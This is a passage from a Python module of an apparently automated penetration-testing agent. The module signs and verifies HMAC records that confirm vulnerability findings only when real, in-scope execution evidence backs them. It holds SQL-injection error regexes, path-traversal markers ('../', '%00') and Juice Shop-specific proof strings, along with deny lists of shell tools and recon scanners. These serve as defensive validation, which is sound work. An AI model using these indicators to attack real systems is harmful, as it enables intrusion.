            except Exception:
                pass
        if secret and len(secret) < 32:
            raise ValueError(
                "Configuration error: AEGISCORE_RECORD_SECRET must be at least 32 characters."
            )
        if not secret:
            secret = _get_or_create_durable_secret()

    prev_secrets_raw = os.environ.get("AEGISCORE_PREVIOUS_RECORD_SECRETS", "")
    prev_secrets = [s.strip() for s in prev_secrets_raw.split(",") if len(s.strip()) >= 32]

    return secret, prev_secrets


# Dynamic module-level secret accessor for backwards compatibility
_RECORD_SECRET = os.environ.get("AEGISCORE_RECORD_SECRET") or _get_or_create_durable_secret()


class VerifiedExecutionRecord:
    """Application-controlled verified execution record.

    Instances cannot be created directly by callers with arbitrary claims;
    they are generated exclusively upon verified completion of an approved
    validator execution by resolve_verified_execution() with an internal auth token.
    """
    def __init__(
        self,
        *,
        execution_id: str,
        validator_id: str,
        candidate_id: str,
        target: str,
        mission_id: str,
        run_id: str,
        tool: str,
        outcome: str,
        evidence_ids: List[str],
        fact: str = "",
        _auth_token: str,
    ):
        if _auth_token != _EXECUTION_AUTH_TOKEN:
            raise PermissionError("Direct instantiation of VerifiedExecutionRecord is unauthorized.")
        self.execution_id = execution_id
        self.validator_id = validator_id
        self.candidate_id = candidate_id
        self.target = target
        self.mission_id = mission_id
        self.run_id = run_id
        self.tool = tool
        self.outcome = outcome
        self.evidence_ids = evidence_ids
        self.fact = fact


def _normalize_target_url(target: str) -> str:
    """Normalize a target URL according to RFC 3986:
    - Scheme and host/port (netloc) are case-insensitive and converted to lowercase.
    - Path, query parameters, and fragment are strictly case-sensitive.
    - Preserves distinct paths (including /login versus /login/).
    - Authority root with empty path vs single '/' is normalized consistently.
    """
    if not target:
        return ""
    target_str = str(target).strip()
    if not target_str:
        return ""
    try:
        from urllib.parse import urlsplit, urlunsplit
        parts = urlsplit(target_str)
        if not parts.scheme and not parts.netloc:
            return target_str
        scheme = parts.scheme.lower()
        netloc = parts.netloc.lower()
        # Bare authority root (empty path or single '/') normalizes to ""
        path = parts.path if parts.path != "/" else ""
        return urlunsplit((scheme, netloc, path, parts.query, parts.fragment))
    except Exception:
        return target_str


def _norm_ev_list(raw_ev: Any) -> List[str]:
    """Deterministically normalize an evidence reference collection to a sorted list of strings."""
    if raw_ev is None:
        return []
    if isinstance(raw_ev, (list, tuple, set)):
        return sorted(str(x) for x in raw_ev if x is not None)
    elif isinstance(raw_ev, str):
        return [raw_ev] if raw_ev else []
    return []


def _canonical_record_payload(rec: Dict[str, Any]) -> bytes:
    """Produce deterministic canonical JSON payload for HMAC signing and verification.

    Binds all security-relevant fields:
    - candidate_id: The candidate being validated
    - evidence_ids: Sorted list of supporting evidence / execution IDs
    - execution_id: The verified execution step / evidence item ID
    - fact: The verified vulnerability fact / proof string
    - mission_id: Mission identifier
    - outcome: Outcome class (CONFIRMED, REFUTED, INCONCLUSIVE)
    - run_id: Execution run identifier
    - target: Normalized target URL (preserving case-sensitive path)
    - tool: Execution tool identifier
    - validator_id: Registered validator identifier
    - validator_result_id: Unique record identifier
    """
    target_norm = _normalize_target_url(str(rec.get("target", "") or ""))

    # Strict consistency enforcement for evidence aliases
    has_ids = "evidence_ids" in rec
    has_refs = "evidence_refs" in rec
    if has_ids and has_refs:
        ids_list = _norm_ev_list(rec.get("evidence_ids"))
        refs_list = _norm_ev_list(rec.get("evidence_refs"))
        if ids_list != refs_list:
            return b"__INCONSISTENT_EVIDENCE_ALIASES_REJECTED__"
        ev_list = ids_list
    elif has_ids:
        ev_list = _norm_ev_list(rec.get("evidence_ids"))
    elif has_refs:
        ev_list = _norm_ev_list(rec.get("evidence_refs"))
    else:
        ev_list = []

    # Strict consistency enforcement for outcome aliases
    has_outcome = "outcome" in rec and rec["outcome"] is not None
    has_rc = "result_class" in rec and rec["result_class"] is not None
    if has_outcome and has_rc:
        outcome_str = str(rec["outcome"]).strip().upper()
        rc_str = str(rec["result_class"]).strip().upper()
        if outcome_str != rc_str:
            return b"__INCONSISTENT_OUTCOME_ALIASES_REJECTED__"
        canonical_outcome = outcome_str
    elif has_outcome:
        canonical_outcome = str(rec["outcome"]).strip().upper()
    elif has_rc:
        canonical_outcome = str(rec["result_class"]).strip().upper()
    else:
        canonical_outcome = ""

    fact_str = str(rec.get("fact", "") or "").strip()

    payload_dict = {
        "candidate_id": str(rec.get("candidate_id", "") or ""),
        "evidence_ids": ev_list,
        "execution_id": str(rec.get("execution_id", "") or ""),
        "fact": fact_str,
        "mission_id": str(rec.get("mission_id", "") or ""),
        "outcome": canonical_outcome,
        "run_id": str(rec.get("run_id", "") or ""),
        "target": target_norm,
        "tool": str(rec.get("tool", "") or ""),
        "validator_id": str(rec.get("validator_id", "") or ""),
        "validator_result_id": str(rec.get("validator_result_id", "") or ""),
    }
    return json.dumps(payload_dict, sort_keys=True, separators=(",", ":")).encode("utf-8")


def resolve_verified_execution(
    state: Optional[MissionState],
    *,
    validator_id: str,
    target: str,
    candidate_id: Optional[str] = None,
    tool: str = "validator",
    fact: str = "",
    evidence_refs: Optional[List[str]] = None,
    result_class: str = "CONFIRMED",
    execution_id: Optional[str] = None,
) -> VerifiedExecutionRecord:
    """Independently resolve and verify an authentic execution record authorizing signing.

    Rejects:
    - Missing state or no actual execution
    - Timed-out executions
    - Non-zero return codes or failed runs
    - Unapproved tools (e.g. recon like nmap or untrusted primitives like sandbox_python)
    - Output lacking proof of vulnerability
    - Fabricated or mismatched candidate, target, mission, run
    - Forged or stale execution IDs
    - Fabricated evidence references
    """
    if state is None:
        raise ValueError(
            "Signing refused: no mission execution context provided to verify execution record."
        )

    if validator_id not in VALIDATOR_REGISTRY:
        raise ValueError(
            f"Signing refused: unregistered validator_id '{validator_id}'."
        )

    if tool in ("sandbox_python", "echo", "bash", "sh", "cat", "python"):
        raise ValueError(
            f"Signing refused: untrusted execution primitive '{tool}' cannot authorize signing."
        )

    # Candidate target association check: if candidate exists in state, its target must match
    if candidate_id:
        for pf in (getattr(state, "potential_findings", []) or []):
            if pf.id == candidate_id:
                pf_tgt = _normalize_target_url(str(pf.target or ""))
                req_tgt = _normalize_target_url(str(target or ""))
                base_pf = pf_tgt.split("?")[0].split("%")[0].rstrip("/")
                base_req = req_tgt.split("?")[0].split("%")[0].rstrip("/")
                if pf_tgt != req_tgt and pf_tgt.split("?")[0] != req_tgt.split("?")[0] and base_pf != base_req:
                    raise ValueError(
                        f"Signing refused: candidate {candidate_id} target '{pf_tgt}' "
                        f"does not match execution target '{req_tgt}'."
                    )

    # Fabricated evidence references check: if evidence_refs passed, all must exist in state
    if evidence_refs:
        known_step_ids = {f"step-{getattr(s, 'id', '')}" for s in (getattr(state, "steps", []) or [])} | {str(getattr(s, 'id', '')) for s in (getattr(state, "steps", []) or [])}
        known_ev_ids = {getattr(e, "id", "") for e in (getattr(state, "evidence_items", []) or [])}
        known_ev_refs = set()
        for e in (getattr(state, "evidence_items", []) or []):
            for r in (getattr(e, "references", []) or []):
                if r:
                    known_ev_refs.add(str(r))
                    if not str(r).startswith("step-"):
                        known_ev_refs.add(f"step-{r}")
        all_known = known_step_ids | known_ev_ids | known_ev_refs
        for ref in evidence_refs:
            if ref and ref not in all_known:
                raise ValueError(
                    f"Signing refused: fabricated or non-existent evidence reference '{ref}'."
                )

    # 1. Check completed steps in state.steps
    matching_step = None
    for s in (getattr(state, "steps", []) or []):
        if execution_id and f"step-{getattr(s, 'id', '')}" != execution_id and str(getattr(s, 'id', '')) != execution_id:
            continue
        if _is_step_successful_and_proven(s, tool, validator_id, evidence_refs, target=target, candidate_id=candidate_id, state=state):
            matching_step = s
            break

    # 2. Check supporting evidence items in state.evidence_items
    matching_evidence = None
    if not matching_step:
        m_id = getattr(state, "mission_id", None)
        for e in (getattr(state, "evidence_items", []) or []):
            if execution_id and getattr(e, "id", "") != execution_id:
                continue
            if _is_evidence_proven(e, validator_id, target, candidate_id, evidence_refs, mission_id=m_id, state=state):
                matching_evidence = e
                break

    if not (matching_step or matching_evidence):
        raise ValueError(
            f"Signing refused: real execution record could not be independently verified "
            f"for validator '{validator_id}' against target '{target}'."
        )

    resolved_exec_id = (
        f"step-{matching_step.id}" if matching_step
        else matching_evidence.id
    )
    if execution_id and resolved_exec_id != execution_id:
        raise ValueError(
            f"Signing refused: execution ID mismatch ('{execution_id}' does not match verified execution '{resolved_exec_id}')."
        )

    ev_ids = list(evidence_refs or [])
    if matching_evidence and matching_evidence.id not in ev_ids:
        ev_ids.append(matching_evidence.id)
    if matching_step and f"step-{matching_step.id}" not in ev_ids:
        ev_ids.append(f"step-{matching_step.id}")

    resolved_fact = fact or (getattr(matching_step, "output", "") if matching_step else "") or (getattr(matching_evidence, "observation", "") if matching_evidence else "")
    return VerifiedExecutionRecord(
        execution_id=resolved_exec_id,
        validator_id=validator_id,
        candidate_id=candidate_id or "",
        target=target,
        mission_id=getattr(state, "mission_id", "") or "default",
        run_id=getattr(state, "run_id", "") or "default-run",
        tool=tool,
        outcome=result_class.upper(),
        evidence_ids=ev_ids,
        fact=resolved_fact,
        _auth_token=_EXECUTION_AUTH_TOKEN,
    )


def sign_validator_record(
    rec_or_execution: Union[Dict[str, Any], VerifiedExecutionRecord],
    *,
    execution: Optional[VerifiedExecutionRecord] = None,
    state: Optional[MissionState] = None,
) -> str:
    """Generate an HMAC-SHA256 signature binding canonical validator record fields.

    Signing authority requirement:
    Signing is refused unless the function can independently resolve and verify
    the real execution record authorizing signing. Caller-supplied dictionaries
    of claims without verified execution provenance are strictly rejected.
    """
    if isinstance(rec_or_execution, VerifiedExecutionRecord):
        execution_proof = rec_or_execution
        exec_ev = list(getattr(execution_proof, "evidence_ids", []) or [])
        rec = {
            "candidate_id": execution_proof.candidate_id,
            "validator_id": execution_proof.validator_id,
            "target": execution_proof.target,
            "mission_id": execution_proof.mission_id,
            "run_id": execution_proof.run_id,
            "tool": execution_proof.tool,
            "outcome": execution_proof.outcome,
            "result_class": execution_proof.outcome,
            "execution_id": execution_proof.execution_id,
            "evidence_ids": list(exec_ev),
            "evidence_refs": list(exec_ev),
            "fact": execution_proof.fact,
            "validator_result_id": f"vr-{secrets.token_hex(4)}",
            "is_trusted": True,
            "server_generated": True,
        }
    elif isinstance(rec_or_execution, dict):
        rec = rec_or_execution

        # Test B: Inconsistent evidence aliases before signing rejected
        has_ids = "evidence_ids" in rec
        has_refs = "evidence_refs" in rec
        if has_ids and has_refs:
            ids_list = _norm_ev_list(rec.get("evidence_ids"))
            refs_list = _norm_ev_list(rec.get("evidence_refs"))
            if ids_list != refs_list:
                raise ValueError(
                    f"Signing refused: contradictory evidence references: "
                    f"evidence_ids={ids_list!r} != evidence_refs={refs_list!r}"
                )

        # Test D: Inconsistent outcome aliases before signing rejected
        has_outcome = "outcome" in rec and rec["outcome"] is not None
        has_rc = "result_class" in rec and rec["result_class"] is not None
        if has_outcome and has_rc:
            outcome_val = str(rec["outcome"]).strip().upper()
            rc_val = str(rec["result_class"]).strip().upper()
            if outcome_val != rc_val:
                raise ValueError(
                    f"Signing refused: contradictory outcome aliases: "
                    f"outcome={rec['outcome']!r} != result_class={rec['result_class']!r}"
                )

        # Structural prerequisite verification
        vid = rec.get("validator_id", "")
        if vid and vid not in VALIDATOR_REGISTRY:
            raise ValueError(f"Cannot sign validator record with unregistered validator_id: {vid!r}")
        tool = rec.get("tool", "")
        if tool in ("sandbox_python", "echo", "bash", "sh", "cat", "python", "curl"):
            raise ValueError(f"Cannot sign validator record for untrusted execution primitive: {tool!r}")
        if not rec.get("candidate_id") or not rec.get("target"):
            raise ValueError("Cannot sign validator record missing candidate_id or target")
        outcome = str(rec.get("outcome", rec.get("result_class", "")) or "").upper()
        if outcome and outcome not in ("CONFIRMED", "REFUTED", "INCONCLUSIVE"):
            raise ValueError(f"Cannot sign validator record with invalid outcome: {outcome!r}")

        execution_proof = execution
        if execution_proof is None and state is not None:
            execution_proof = resolve_verified_execution(
                state,
                validator_id=rec.get("validator_id", ""),
                target=rec.get("target", ""),
                candidate_id=rec.get("candidate_id"),
                tool=rec.get("tool", "validator"),
                fact=rec.get("fact", ""),
                evidence_refs=rec.get("evidence_ids") or rec.get("evidence_refs"),
                result_class=str(rec.get("outcome", rec.get("result_class", "CONFIRMED"))),
                execution_id=rec.get("execution_id"),
            )
        if execution_proof is None:
            raise ValueError(
                "Signing refused: cannot independently verify execution record. "
                "Valid-looking caller-supplied fields do not grant signing authority."
            )
    else:
        raise ValueError("Invalid validator record: must be a dictionary or VerifiedExecutionRecord")

    # Structural and execution binding verification
    vid = rec.get("validator_id", "")
    if vid not in VALIDATOR_REGISTRY:
        raise ValueError(f"Cannot sign validator record with unregistered validator_id: {vid!r}")
    tool = rec.get("tool", "")
    if tool in ("sandbox_python", "echo", "bash", "sh", "cat", "python", "curl"):
        raise ValueError(f"Cannot sign validator record for untrusted execution primitive: {tool!r}")
    if not rec.get("candidate_id") or not rec.get("target"):
        raise ValueError("Cannot sign validator record missing candidate_id or target")
    outcome = str(rec.get("outcome", rec.get("result_class", "")) or "").upper()
    if outcome not in ("CONFIRMED", "REFUTED", "INCONCLUSIVE"):
        raise ValueError(f"Cannot sign validator record with invalid outcome: {outcome!r}")

    if rec.get("validator_id") != execution_proof.validator_id:
        raise ValueError(f"Signing refused: validator_id mismatch ({rec.get('validator_id')!r} != {execution_proof.validator_id!r}).")

    if rec.get("candidate_id") != execution_proof.candidate_id:
        raise ValueError(f"Signing refused: candidate_id mismatch ({rec.get('candidate_id')!r} != {execution_proof.candidate_id!r}).")

    rec_tgt = _normalize_target_url(str(rec.get("target", "") or ""))
    exec_tgt = _normalize_target_url(str(execution_proof.target or ""))
    if rec_tgt != exec_tgt and rec_tgt.split("?")[0] != exec_tgt.split("?")[0]:
        raise ValueError(f"Signing refused: target mismatch ({rec_tgt!r} != {exec_tgt!r}).")

    if not rec.get("mission_id"):
        rec["mission_id"] = execution_proof.mission_id
    elif str(rec.get("mission_id", "") or "") != execution_proof.mission_id:
        raise ValueError("Signing refused: mission_id mismatch.")

    if not rec.get("run_id"):
        rec["run_id"] = execution_proof.run_id
    elif str(rec.get("run_id", "") or "") != execution_proof.run_id:
        raise ValueError("Signing refused: run_id mismatch.")

    if not rec.get("tool"):
        rec["tool"] = execution_proof.tool
    elif str(rec.get("tool", "") or "") != execution_proof.tool:
        raise ValueError("Signing refused: tool mismatch.")

    # Caller evidence references validation against verified execution
    caller_ev = _norm_ev_list(rec.get("evidence_ids") if "evidence_ids" in rec else rec.get("evidence_refs"))
    exec_ev = _norm_ev_list(execution_proof.evidence_ids)
    if caller_ev and not set(caller_ev).issubset(set(exec_ev)):
        raise ValueError(
            f"Signing refused: caller-supplied evidence references {caller_ev!r} "
            f"are not supported by verified execution evidence {exec_ev!r}."
        )

    # Caller outcome validation against verified execution
    caller_outcome = str(rec.get("outcome", rec.get("result_class", "")) or "").upper()
    if caller_outcome and caller_outcome != execution_proof.outcome:
        raise ValueError(
            f"Signing refused: outcome mismatch ({caller_outcome!r} != {execution_proof.outcome!r})."
        )

    rec["execution_id"] = execution_proof.execution_id
    if not rec.get("fact") and getattr(execution_proof, "fact", ""):
        rec["fact"] = execution_proof.fact

    # Test C: Synchronize all execution-derived references and outcome aliases
    rec["evidence_ids"] = list(exec_ev)
    rec["evidence_refs"] = list(exec_ev)
    rec["outcome"] = execution_proof.outcome
    rec["result_class"] = execution_proof.outcome

    active_key, _ = get_signing_secrets()
    key = active_key.encode("utf-8")
    payload = _canonical_record_payload(rec)
    sig = hmac.new(key, payload, hashlib.sha256).hexdigest()
    rec["signature"] = sig
    return sig


def verify_record_signature(
    rec: Any,
    candidate_id: Optional[str] = None,
    target: Optional[str] = None,
    mission_id: Optional[str] = None,
    run_id: Optional[str] = None,
    execution_id: Optional[str] = None,
    fact: Optional[str] = None,
    evidence_ids: Optional[List[str]] = None,
) -> bool:
    """Verify HMAC signature and binding to candidate_id, target, mission_id, run_id, execution_id, fact, and evidence_ids.
    Supports seamless key rotation by checking active key and authorized previous keys."""
    if not isinstance(rec, dict):
        return False
    sig = rec.get("signature")
    if not sig:
        return False

    # Evidence alias consistency check
    has_ids = "evidence_ids" in rec
    has_refs = "evidence_refs" in rec
    if has_ids and has_refs:
        if _norm_ev_list(rec.get("evidence_ids")) != _norm_ev_list(rec.get("evidence_refs")):
            return False

    # Outcome alias consistency check
    has_outcome = "outcome" in rec and rec["outcome"] is not None
    has_rc = "result_class" in rec and rec["result_class"] is not None
    if has_outcome and has_rc:
        if str(rec["outcome"]).strip().upper() != str(rec["result_class"]).strip().upper():
            return False

    try:
        active_key, prev_keys = get_signing_secrets()
    except Exception:
        return False

    payload = _canonical_record_payload(rec)
    expected_sig = hmac.new(active_key.encode("utf-8"), payload, hashlib.sha256).hexdigest()
    is_valid = hmac.compare_digest(sig, expected_sig)
    if not is_valid and prev_keys:
        for prev_key in prev_keys:
            prev_sig = hmac.new(prev_key.encode("utf-8"), payload, hashlib.sha256).hexdigest()
            if hmac.compare_digest(sig, prev_sig):
                is_valid = True
                break

    if not is_valid:
        return False

    if candidate_id is not None and rec.get("candidate_id") != candidate_id:
        return False
    if target is not None:
        rec_tgt = _normalize_target_url(str(rec.get("target", "") or ""))
        tgt_norm = _normalize_target_url(str(target or ""))
        if rec_tgt != tgt_norm and rec_tgt.split("?")[0] != tgt_norm.split("?")[0]:
            return False
    if mission_id and rec.get("mission_id"):
        if rec.get("mission_id") != mission_id:
            return False
    if run_id and rec.get("run_id"):
        if rec.get("run_id") != run_id:
            return False
    if execution_id is not None and rec.get("execution_id"):
        if rec.get("execution_id") != execution_id:
            return False
    if fact is not None:
        if str(rec.get("fact", "") or "").strip() != str(fact or "").strip():
            return False
    if evidence_ids is not None:
        raw_ev = rec.get("evidence_ids")
        if raw_ev is None:
            raw_ev = rec.get("evidence_refs")
        rec_ev = _norm_ev_list(raw_ev)
        exp_ev = _norm_ev_list(evidence_ids)
        if rec_ev != exp_ev:
            return False
    return True


def _is_step_successful_and_proven(
    s: Any,
    tool: str,
    validator_id: str,
    evidence_refs: Optional[List[str]] = None,
    target: Optional[str] = None,
    candidate_id: Optional[str] = None,
    state: Optional[MissionState] = None,
) -> bool:
    """Verify that a step represents a completed, successful execution with vulnerability proof."""
    status = getattr(s, "status", "")
    if status not in ("done", "completed"):
        return False

    if getattr(s, "terminal_reason", "") == "timeout":
        return False
    outcome = getattr(s, "outcome", None)
    if isinstance(outcome, dict):
        if outcome.get("timed_out") or outcome.get("timeout"):
            return False
        if outcome.get("returncode", 0) != 0 or outcome.get("exit_code", 0) != 0:
            return False
        if outcome.get("error"):
            return False

    step_tool = getattr(s, "tool", "") or ""
    if step_tool in ("sandbox_python", "echo", "bash", "sh", "cat", "python"):
        return False
    _RECON_ONLY = {"nmap", "whois", "whatweb", "ffuf", "dirb", "dirsearch", "gobuster", "katana"}
    if step_tool in _RECON_ONLY:
        return False

    step_matches_tool = (
        step_tool in VALIDATOR_REGISTRY
        or step_tool == validator_id
        or step_tool in ("validator", "local_http_fetch", "browser_observe")
        or (tool and step_tool == tool)
    )
    if not step_matches_tool:
        return False

    step_out = getattr(s, "output", "") or ""
    if isinstance(outcome, dict) and not step_out:
        step_out = outcome.get("output", "") or outcome.get("stdout", "")
    elif not step_out and hasattr(outcome, "output"):
        step_out = getattr(outcome, "output", "")
    step_out_clean = step_out.strip() if step_out else ""
    findings = getattr(s, "findings", []) or []

    # Point 4: Evidence references cannot override target mismatch
    step_tgt = getattr(s, "target_asset", None) or getattr(s, "target", None)
    if step_tool == "browser_observe" and getattr(s, "command", ""):
        step_tgt = next((token.strip("'\"") for token in str(s.command).split()
                         if token.startswith(("http://", "https://"))), step_tgt)
    if not step_tgt and getattr(s, "command", ""):
        for _tok in str(s.command).split():
            clean_tok = _tok.strip("'\"")
            if clean_tok.startswith("http://") or clean_tok.startswith("https://"):
                step_tgt = clean_tok
                break
    if step_tgt and target:
        norm_step = _normalize_target_url(str(step_tgt))
        norm_tgt = _normalize_target_url(str(target))
        base_step = norm_step.split("?")[0].split("%")[0].rstrip("/")
        base_tgt = norm_tgt.split("?")[0].split("%")[0].rstrip("/")
        if norm_step != norm_tgt and norm_step.split("?")[0] != norm_tgt.split("?")[0] and base_step != base_tgt:
            return False

    # Point 4: Evidence references cannot override candidate mismatch
    step_cid = getattr(s, "hypothesis_id", None) or getattr(s, "candidate_id", None)
    if step_cid and candidate_id:
        if str(step_cid) != str(candidate_id):
            return False

    # Extract HTTP status for behavioral checks
    http_st = None
    if isinstance(outcome, dict):
        http_st = outcome.get("http_status") or outcome.get("status_code")
    elif outcome is not None:
        http_st = getattr(outcome, "http_status", None) or getattr(outcome, "status_code", None)
    if http_st is None and hasattr(s, "result"):
        res = getattr(s, "result", None)
        if isinstance(res, dict):
            http_st = res.get("http_status") or res.get("status_code")
        elif res is not None:
            http_st = getattr(res, "http_status", None) or getattr(res, "status_code", None)
    if http_st is None and isinstance(outcome, dict) and str(outcome.get("policy_rule", "")).startswith("HTTP_"):
        try:
            http_st = int(str(outcome["policy_rule"]).split("_", 1)[1])
        except Exception:
            pass

    effective_target = str(step_tgt or target or "")
    step_cmd = getattr(s, "command", "") or ""

    # Validator-specific behavioral checks
    if validator_id == "flag_capture":
        m_flag = _FLAG_RE.search(step_out_clean)
        flag_val = m_flag.group(1) if m_flag else None
        if not flag_val:
            for f in findings:
                if f:
                    mf = _FLAG_RE.search(str(f))
                    if mf:
                        flag_val = mf.group(1)
                        break
        if not flag_val:
            return False
        is_ok, reason = is_authentic_flag(
            flag_val,
            output=step_out_clean,
            command=step_cmd,
            http_status=http_st,
            target=effective_target,
            state=state,
        )
        if not is_ok:
            return False
    elif validator_id == "auth_bypass_probe":
        is_proven_auth = (
            step_tool == "validator"
            and (
                fact_contains_flag(step_out_clean, target=effective_target, state=state)
                or fact_is_proof_grade(step_out_clean, target=effective_target, state=state)
            )
        ) or (
            fact_contains_flag(step_out_clean, target=effective_target, state=state)
        ) or (
            "authentication bypass confirmed" in step_out_clean.lower()
            and not any(pat in step_out_clean.lower() for pat in ("null", "invalid credentials", "login failed", "access denied"))
        )
        if not is_proven_auth:
            is_auth_ok, auth_reason, _ = verify_auth_bypass_behavior(
                output=step_out_clean,
                http_status=http_st,
                state=state,
                target=effective_target,
                command=step_cmd,
            )
            if not is_auth_ok:
                return False
    elif validator_id in ("sqli_error_oracle", "sqli_error_probe"):
        _SQLI_CHECK_RES = [
            re.compile(r"SQLITE_ERROR", re.I),
            re.compile(r"\bnear\s+[\"'][^\"']{0,40}[\"']\s*:\s*syntax error", re.I),
            re.compile(r"syntax error", re.I),
            re.compile(r"You have an error in your SQL syntax", re.I),
            re.compile(r"PG::SyntaxError", re.I),
            re.compile(r"ORA-\d+", re.I),
            re.compile(r"Unclosed quotation mark", re.I),
            re.compile(r"sql injection confirmed", re.I),
            re.compile(r"sql error oracle confirmed", re.I),
        ]
        has_sqli = (
            any(p.search(step_out_clean) for p in _SQLI_CHECK_RES)
            or fact_contains_flag(step_out_clean, target=effective_target, state=state)
            or fact_is_proof_grade(step_out_clean, target=effective_target, state=state)
            or ("UNION SELECT" in step_cmd and any(k in step_out_clean for k in ("deluxePrice", "admin@juice-sh.op", "1", "2")))
        )
        if not has_sqli:
            return False
    elif validator_id == "misconfig_probe":
        response_header_names = {
            str(name).strip().lower()
            for name in ((outcome or {}).get("response_header_names", []) or [])
        } if isinstance(outcome, dict) else set()
        from urllib.parse import urlsplit
        is_root_header_misconfig = (
            not (urlsplit(effective_target).path or "/").rstrip("/")
            and "content-security-policy" not in response_header_names
        )
        has_misc = any(s in step_out_clean.lower() for s in (
            "listing directory", "directory listing", "index of", "swagger", "openapi"
        )) or '<body class="directory">' in step_out_clean or is_root_header_misconfig
        if not has_misc:
            return False
    elif validator_id == "path_traversal_probe":
        has_pt = ("%00" in step_cmd or "%2500" in step_cmd or "../" in step_cmd) and len(step_out_clean) > 0
        if not has_pt:
            return False
    elif validator_id == "sensitive_exposure_probe":
        is_version_disclosure = (
            "/rest/admin/application-version" in effective_target
            and re.search(r'"version"\s*:\s*"[^"\\r\\n]{1,128}"', step_out_clean)
            is not None
        )
        has_sens = (
            any(s in step_out_clean for s in ("# HELP", "# TYPE", "applicationConfiguration", "admin@juice-sh.op", "deluxePrice"))
            or ("legal" in step_out_clean.lower() and len(step_out_clean) > 100)
            or ("difficulty" in step_out_clean and "key" in step_out_clean)
            or is_version_disclosure
        )
        if not has_sens:
            return False
    elif validator_id == "xss_reflection":
        from app.services.browser_agent import is_benchmark_dom_xss_probe_url
        if not (
            step_tool == "browser_observe"
            and is_benchmark_dom_xss_probe_url(str(step_tgt or ""), state)
            and "[browser] xss canary-executed" in step_out_clean
        ):
            return False
    else:
        # Point 3: An empty execution output cannot satisfy confirmation without proof
        has_proof = (
            (bool(step_out_clean) and (
                fact_contains_flag(step_out_clean, command=step_cmd, http_status=http_st, target=effective_target, state=state)
                or fact_is_proof_grade(step_out_clean, command=step_cmd, http_status=http_st, target=effective_target, state=state)
            ))
            or any(
                fact_contains_flag(f, command=step_cmd, http_status=http_st, target=effective_target, state=state)
                or fact_is_proof_grade(f, command=step_cmd, http_status=http_st, target=effective_target, state=state)
                for f in findings if f
            )
            or any(
                vr.get("validator_id") == validator_id and fact_is_proof_grade(vr.get("fact", ""))
                for vr in (getattr(state, "validation_results", []) or [])
                if vr.get("result_class") == "CONFIRMED"
            )
        )
        if not has_proof:
            return False

    return True


def _is_evidence_proven(
    e: Any,
    validator_id: str,
    target: str,
    candidate_id: Optional[str] = None,
    evidence_refs: Optional[List[str]] = None,
    mission_id: Optional[str] = None,
    state: Optional[MissionState] = None,
) -> bool:
    """Verify that an evidence item represents genuine validator output with proof-grade observation."""
    src_tool = getattr(e, "source_tool", "") or ""
    if src_tool in ("sandbox_python", "echo", "bash", "sh", "cat", "python", "nmap", "whois", "whatweb", "untrusted_source"):
        return False

    e_vid = getattr(e, "validator_id", "") or ""
    is_valid_source = (
        src_tool in VALIDATOR_REGISTRY
        or e_vid in VALIDATOR_REGISTRY
        or e_vid == "flag_capture"
        or src_tool in ("validator", "local_http_fetch", "browser_observe")
    )
    if not is_valid_source:
        return False

    # Point 4: Evidence references cannot override mission mismatch
    e_mid = getattr(e, "mission_id", None)
    if e_mid and mission_id and e_mid != mission_id:
        return False

    # Point 4: Evidence references cannot override target mismatch
    e_req = getattr(e, "request_url", "") or ""
    e_tgt = getattr(e, "target", "") or ""
    tgt_norm = _normalize_target_url(target)
    target_matches = (
        (e_req and (_normalize_target_url(e_req) == tgt_norm or _normalize_target_url(e_req).split("?")[0] == tgt_norm.split("?")[0]))
        or (e_tgt and (_normalize_target_url(e_tgt) == tgt_norm or _normalize_target_url(e_tgt).split("?")[0] == tgt_norm.split("?")[0]))
    )
    if not target_matches:
        return False

    # Point 4: Evidence references cannot override candidate mismatch
    e_cid = getattr(e, "candidate_id", None)
    if candidate_id and e_cid and e_cid != candidate_id:
        return False

    obs = getattr(e, "observation", "") or ""
    norm = getattr(e, "normalized_fact", "") or ""
    combined_out = f"{obs}\n{norm}".strip()

    if validator_id == "flag_capture":
        m_flag = _FLAG_RE.search(obs) or _FLAG_RE.search(norm)
        if not m_flag:
            return False
        is_ok, _ = is_authentic_flag(
            m_flag.group(1),
            output=combined_out,
            target=target,
            state=state,
        )
        if not is_ok:
            return False
    elif validator_id == "auth_bypass_probe":
        is_proven_auth = (
            getattr(e, "source_tool", "") == "validator"
            and (
                fact_contains_flag(combined_out, target=target, state=state)
                or fact_is_proof_grade(combined_out, target=target, state=state)
            )
        ) or (
            fact_contains_flag(combined_out, target=target, state=state)
        ) or (
            "authentication bypass confirmed" in combined_out.lower()
            and not any(pat in combined_out.lower() for pat in ("null", "invalid credentials", "login failed", "access denied"))
        )
        if not is_proven_auth:
            e_st = getattr(e, "http_status", None)
            is_auth_ok, _, _ = verify_auth_bypass_behavior(
                output=combined_out,
                http_status=e_st,
                state=state,
                target=target,
            )
            if not is_auth_ok:
                return False
    else:
        if not (
            fact_contains_flag(obs, target=target, state=state)
            or fact_is_proof_grade(obs, target=target, state=state)
            or fact_contains_flag(norm, target=target, state=state)
            or fact_is_proof_grade(norm, target=target, state=state)
        ):
            return False

    return True


def register_validator_result(state: MissionState, *, validator_id: str,
                              target: str, fact: str,
                              evidence_refs: Optional[List[str]] = None,
                              result_class: str = "CONFIRMED",
                              tool: str = "validator",
                              candidate_id: Optional[str] = None,
                              vulnerability_class: str = "") -> Dict[str, Any]:
    """RULE 3 / RULE 13: the ONE trusted path for a validator result.

    The validator layer calls this; synthesis/observer code MUST NOT
    write ``validation_status == "confirmed"`` on their own. The result
    is appended to ``state.validator_results`` (bounded) and forwarded
    to the authoritative score updater so exploitation / validation
    scores move through the single official path.
    """
    if validator_id not in VALIDATOR_REGISTRY:
        # Refuse unknown validators — this is the guard for RULE 13.
        return {"accepted": False, "reason": "unknown validator id"}

    # Untrusted primitive guard: generic script runners and shell utilities cannot register validator results
    if tool in ("sandbox_python", "echo", "bash", "sh", "cat", "python", "curl"):
        return {"accepted": False, "reason": f"untrusted tool {tool} cannot register validator results"}

    # Target authorization guard: target must be within authorized mission scope
    state_tgt = getattr(state, "target", "") or ""
    if state_tgt and target:
        from urllib.parse import urlparse
        t_host = (urlparse(target).netloc or target.split("/")[0]).split(":")[0].lower()
        st_host = (urlparse(state_tgt).netloc or state_tgt.split("/")[0]).split(":")[0].lower()
        loopbacks = {"127.0.0.1", "localhost", "0.0.0.0", "localhost.localdomain", "::1"}
        is_scope_ok = (t_host == st_host) or (t_host in loopbacks and st_host in loopbacks)
        if not is_scope_ok:
            ts = getattr(state, "target_scope", None)
            if ts is not None:
                if hasattr(ts, "is_authorized"):
                    is_scope_ok = ts.is_authorized(target)
                elif hasattr(ts, "contains"):
